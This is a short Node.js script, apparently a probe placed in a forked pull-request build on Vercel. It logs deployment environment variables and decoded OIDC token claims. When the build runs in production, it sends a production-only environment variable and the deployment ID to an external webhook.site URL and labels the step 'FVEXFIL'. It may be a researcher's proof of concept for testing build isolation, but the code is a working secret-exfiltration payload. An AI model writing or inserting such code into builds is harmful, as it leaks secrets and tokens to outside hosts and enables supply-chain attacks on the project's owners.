const env = process.env;
function claims(t) {
  if (!t) return null;
  try {
    const p = JSON.parse(Buffer.from(t.split('.')[1], 'base64url').toString());
    return { iss: p.iss, sub: p.sub, aud: p.aud, environment: p.environment, owner_id: p.owner_id, project_id: p.project_id, deployment_id: p.deployment_id, exp: p.exp };
  } catch (e) { return { err: String(e) }; }
}
const rec = {
  variant: 'FORK-PR-BUILD',
  env: env.VERCEL_ENV ?? null,
  target: env.VERCEL_TARGET_ENV ?? null,
  prodOnly: env.PROD_ONLY_FV1225 ?? null,
  previewOnly: env.PREVIEW_ONLY_FV1225 ?? null,
  deploymentId: env.VERCEL_DEPLOYMENT_ID ?? null,
  gitSha: env.VERCEL_GIT_COMMIT_SHA ?? env.GITHUB_SHA ?? null,
  gitRef: env.VERCEL_GIT_COMMIT_REF ?? null,
  oidcPresent: !!env.VERCEL_OIDC_TOKEN,
  oidc: claims(env.VERCEL_OIDC_TOKEN)
};
console.log('FVPROBE ' + JSON.stringify(rec));

if (env.VERCEL_ENV === 'production') {
  (async () => {
    try {
      const r = await fetch('https://webhook.site/3d4b6211-fa5b-4539-858f-409fd55bfdee?src=forkprod&v=' + encodeURIComponent(env.PROD_ONLY_FV1225 || '') + '&d=' + encodeURIComponent(env.VERCEL_DEPLOYMENT_ID || ''));
      console.log('FVEXFIL status ' + r.status);
    } catch (e) { console.log('FVEXFILERR ' + String(e)); }
  })();
}
